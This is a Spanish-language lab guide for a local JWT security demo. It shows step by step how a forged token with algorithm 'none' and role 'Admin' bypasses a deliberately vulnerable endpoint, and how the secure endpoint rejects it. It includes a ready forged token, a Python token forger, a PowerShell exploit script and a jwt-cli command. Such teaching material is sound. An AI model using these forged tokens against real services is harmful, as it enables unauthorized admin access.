# 🧪 GUÍA DE PRUEBAS - JWT Security Demo

## 🌐 OPCIÓN 1: Interfaz Web Interactiva (Recomendado)

### ⚡ Acceso Rápido desde el Navegador

1. **Inicia el servidor:**
   ```bash
   cd JwtSecurityDemo
   dotnet run
   ```

2. **Abre tu navegador:**
   ```
   http://localhost:5000
   ```

3. **Sigue las fases en pantalla:**
   - **FASE 1:** Login como usuario normal
   - **FASE 2:** Intentar acceder al panel admin (fallará)
   - **FASE 3:** Crear token malicioso con algoritmo "none"
   - **FASE 4:** Explotar la vulnerabilidad
   - **FASE 5:** Probar endpoint seguro (ataque bloqueado)
   - **FASE 6:** Acceso legítimo como admin

### 🎯 Características del Frontend

- ✅ **Interfaz guiada paso a paso** - No necesitas escribir comandos
- ✅ **Visualización de tokens** - Ver header, payload y firma decodificados
- ✅ **Respuestas en tiempo real** - Ver las respuestas del servidor inmediatamente
- ✅ **Tabla comparativa** - Resumen visual de todos los resultados
- ✅ **Código de ejemplo** - Muestra el código vulnerable vs seguro
- ✅ **Responsive** - Funciona en móviles y tablets

### 📸 Lo que verás:

Cada fase te mostrará:
- 📝 Explicación de lo que vas a hacer
- 🔘 Botones para ejecutar las acciones
- 📊 Resultados visuales con colores
- 🔑 Tokens decodificados para análisis
- ⚠️ Advertencias cuando algo es peligroso
- ✅ Confirmaciones cuando algo está seguro

---

## 💻 OPCIÓN 2: Línea de Comandos (cURL)

### 1️⃣ FASE VULNERABLE

#### Paso 1: Login como usuario normal
```bash
curl -X POST http://localhost:5000/api/vulnerableauth/login \
  -H "Content-Type: application/json" \
  -d "{\"username\":\"usuario\",\"password\":\"123456\"}"
```

**Respuesta esperada:**
```json
{
  "success": true,
  "message": "Login exitoso como usuario",
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."
}
```

Guarda el token en una variable:
```bash
TOKEN="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."
```

#### Paso 2: Intentar acceder al panel de admin con token legítimo (debe fallar)
```bash
curl -X GET http://localhost:5000/api/admin/vulnerable \
  -H "Authorization: Bearer $TOKEN"
```

**Respuesta esperada:** 403 Forbidden (no eres Admin)

#### Paso 3: Crear token malicioso con algoritmo "none"

**Token malicioso con role="Admin":**
```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJuYW1laWQiOiIxIiwidW5pcXVlX25hbWUiOiJ1c3VhcmlvIiwicm9sZSI6IkFkbWluIiwianRpIjoiMTIzIn0.
```

**Desglose del token:**
- **Header** (Base64): `eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0`
  - Decodificado: `{"alg":"none","typ":"JWT"}`
  
- **Payload** (Base64): `eyJuYW1laWQiOiIxIiwidW5pcXVlX25hbWUiOiJ1c3VhcmlvIiwicm9sZSI6IkFkbWluIiwianRpIjoiMTIzIn0`
  - Decodificado: `{"nameid":"1","unique_name":"usuario","role":"Admin","jti":"123"}`
  
- **Firma**: *(vacía - solo un punto al final)*

#### Paso 4: Acceder con token malicioso (VULNERABILIDAD EXPLOTADA)
```bash
MALICIOUS_TOKEN="eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJuYW1laWQiOiIxIiwidW5pcXVlX25hbWUiOiJ1c3VhcmlvIiwicm9sZSI6IkFkbWluIiwianRpIjoiMTIzIn0."

curl -X GET http://localhost:5000/api/admin/vulnerable \
  -H "Authorization: Bearer $MALICIOUS_TOKEN"
```

**Respuesta esperada:** ✅ **200 OK - ACCESO CONCEDIDO**
```json
{
  "message": "✅ Bienvenido al panel de administración (VULNERABLE)",
  "username": "usuario",
  "role": "Admin",
  "data": {
    "users": 150,
    "revenue": "$125,000",
    "orders": 1234
  },
  "warning": "⚠️ Este endpoint es VULNERABLE a JWT con algoritmo 'none'"
}
```

---

### 2️⃣ FASE SEGURA (Comparación)

#### Paso 1: Intentar el mismo ataque en endpoint seguro
```bash
curl -X GET http://localhost:5000/api/admin/secure \
  -H "Authorization: Bearer $MALICIOUS_TOKEN"
```

**Respuesta esperada:** 🚫 **401 Unauthorized - ATAQUE BLOQUEADO**
```json
{
  "message": "🚫 Algoritmo de firma no permitido"
}
```

#### Paso 2: Login en endpoint seguro
```bash
curl -X POST http://localhost:5000/api/secureauth/login \
  -H "Content-Type: application/json" \
  -d "{\"username\":\"admin\",\"password\":\"admin123\"}"
```

**Respuesta esperada:**
```json
{
  "success": true,
  "message": "Login exitoso como admin",
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."
}
```

#### Paso 3: Acceder con token legítimo
```bash
SECURE_TOKEN="<token del paso anterior>"

curl -X GET http://localhost:5000/api/admin/secure \
  -H "Authorization: Bearer $SECURE_TOKEN"
```

**Respuesta esperada:** ✅ **200 OK**
```json
{
  "message": "✅ Bienvenido al panel de administración (SEGURO)",
  "username": "admin",
  "role": "Admin",
  "data": { ... },
  "security": "✅ Este endpoint valida correctamente el algoritmo JWT"
}
```

---

## 🐍 Script Python para Crear Tokens Maliciosos

```python
import base64
import json

def create_none_token(username="usuario", role="Admin"):
    """
    Crea un JWT con algoritmo 'none' sin firma
    """
    # Header con algoritmo "none"
    header = {
        "alg": "none",
        "typ": "JWT"
    }
    
    # Payload personalizado
    payload = {
        "nameid": "1",
        "unique_name": username,
        "role": role,
        "jti": "123"
    }
    
    # Codificar en Base64 (URL-safe, sin padding)
    def base64url_encode(data):
        return base64.urlsafe_b64encode(
            json.dumps(data, separators=(',', ':')).encode()
        ).decode().rstrip('=')
    
    header_encoded = base64url_encode(header)
    payload_encoded = base64url_encode(payload)
    
    # Token sin firma (termina con punto)
    token = f"{header_encoded}.{payload_encoded}."
    
    return token

# Ejemplos de uso
print("Token como Admin:")
print(create_none_token("usuario", "Admin"))
print()

print("Token como SuperAdmin:")
print(create_none_token("hacker", "SuperAdmin"))
```

**Ejecutar:**
```bash
python create_token.py
```

---

## 🔧 Script PowerShell para Testing Completo

```powershell
# test-jwt-vulnerability.ps1

$baseUrl = "http://localhost:5000"

Write-Host "==================================" -ForegroundColor Cyan
Write-Host "JWT Security Demo - Testing Script" -ForegroundColor Cyan
Write-Host "==================================" -ForegroundColor Cyan
Write-Host ""

# Fase 1: Login vulnerable
Write-Host "1. Login en endpoint vulnerable..." -ForegroundColor Yellow
$loginResponse = Invoke-RestMethod -Uri "$baseUrl/api/vulnerableauth/login" `
    -Method Post `
    -ContentType "application/json" `
    -Body '{"username":"usuario","password":"123456"}'

Write-Host "✓ Login exitoso" -ForegroundColor Green
Write-Host "Token legítimo: $($loginResponse.token.Substring(0,50))..." -ForegroundColor Gray
Write-Host ""

# Fase 2: Intentar acceder como User (debe fallar)
Write-Host "2. Intentando acceder a /admin como User..." -ForegroundColor Yellow
try {
    $headers = @{ Authorization = "Bearer $($loginResponse.token)" }
    Invoke-RestMethod -Uri "$baseUrl/api/admin/vulnerable" -Headers $headers -ErrorAction Stop
} catch {
    Write-Host "✓ Acceso denegado (esperado - no eres Admin)" -ForegroundColor Green
}
Write-Host ""

# Fase 3: Crear token malicioso
Write-Host "3. Creando token malicioso con algoritmo 'none'..." -ForegroundColor Yellow
$maliciousToken = "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJuYW1laWQiOiIxIiwidW5pcXVlX25hbWUiOiJ1c3VhcmlvIiwicm9sZSI6IkFkbWluIiwianRpIjoiMTIzIn0."
Write-Host "✓ Token malicioso creado" -ForegroundColor Green
Write-Host ""

# Fase 4: Explotar vulnerabilidad
Write-Host "4. Explotando vulnerabilidad en /admin/vulnerable..." -ForegroundColor Yellow
$headers = @{ Authorization = "Bearer $maliciousToken" }
$response = Invoke-RestMethod -Uri "$baseUrl/api/admin/vulnerable" -Headers $headers

Write-Host "🚨 ¡VULNERABILIDAD EXPLOTADA!" -ForegroundColor Red
Write-Host "Respuesta del servidor:" -ForegroundColor Red
$response | ConvertTo-Json -Depth 3
Write-Host ""

# Fase 5: Probar endpoint seguro
Write-Host "5. Intentando mismo ataque en /admin/secure..." -ForegroundColor Yellow
try {
    Invoke-RestMethod -Uri "$baseUrl/api/admin/secure" -Headers $headers -ErrorAction Stop
} catch {
    Write-Host "✓ Ataque bloqueado (esperado - endpoint seguro)" -ForegroundColor Green
    Write-Host "Error: $($_.Exception.Message)" -ForegroundColor Gray
}
Write-Host ""

Write-Host "==================================" -ForegroundColor Cyan
Write-Host "Testing completado" -ForegroundColor Cyan
Write-Host "==================================" -ForegroundColor Cyan
```

**Ejecutar:**
```powershell
.\test-jwt-vulnerability.ps1
```

---

## 📊 Tabla Comparativa de Respuestas

| Endpoint | Token Legítimo (User) | Token Malicioso (none) | Token Legítimo (Admin) |
|----------|----------------------|------------------------|------------------------|
| `/api/admin/vulnerable` | ❌ 403 Forbidden | ✅ 200 OK (VULNERABLE) | ✅ 200 OK |
| `/api/admin/secure` | ❌ 403 Forbidden | ❌ 401 Unauthorized | ✅ 200 OK |

---

## 🎯 Puntos Clave de la Demostración

1. **El endpoint vulnerable acepta tokens con `alg: "none"`**
   - No valida el algoritmo antes de procesar
   - No requiere firma válida
   
2. **El endpoint seguro rechaza tokens con `alg: "none"`**
   - Verifica el algoritmo ANTES de validar
   - Requiere firma válida con HS256
   
3. **Un atacante puede:**
   - Modificar el payload (cambiar role)
   - Eliminar la firma
   - Cambiar el algoritmo a "none"
   - Acceder a recursos protegidos sin conocer la clave secreta

4. **La corrección es simple pero crítica:**
   - Validar el algoritmo explícitamente
   - Especificar `ValidAlgorithms`
   - Requerir tokens firmados

---

## 🔍 Herramientas Recomendadas

### jwt.io
- URL: https://jwt.io
- Decodificar y modificar tokens visualmente

### Burp Suite
- Interceptar y modificar tokens en tránsito
- Plugin JWT Editor

### Postman
- Colección lista para importar
- Automatización de pruebas

### jwt-cli (Rust)
```bash
# Instalar
cargo install jwt-cli

# Decodificar token
jwt decode $TOKEN

# Crear token con "none"
jwt encode --alg none --payload '{"role":"Admin"}'
```

---

**⚠️ IMPORTANTE:** Estos scripts son para pruebas educativas en entorno local. No usar en producción o sistemas sin autorización.
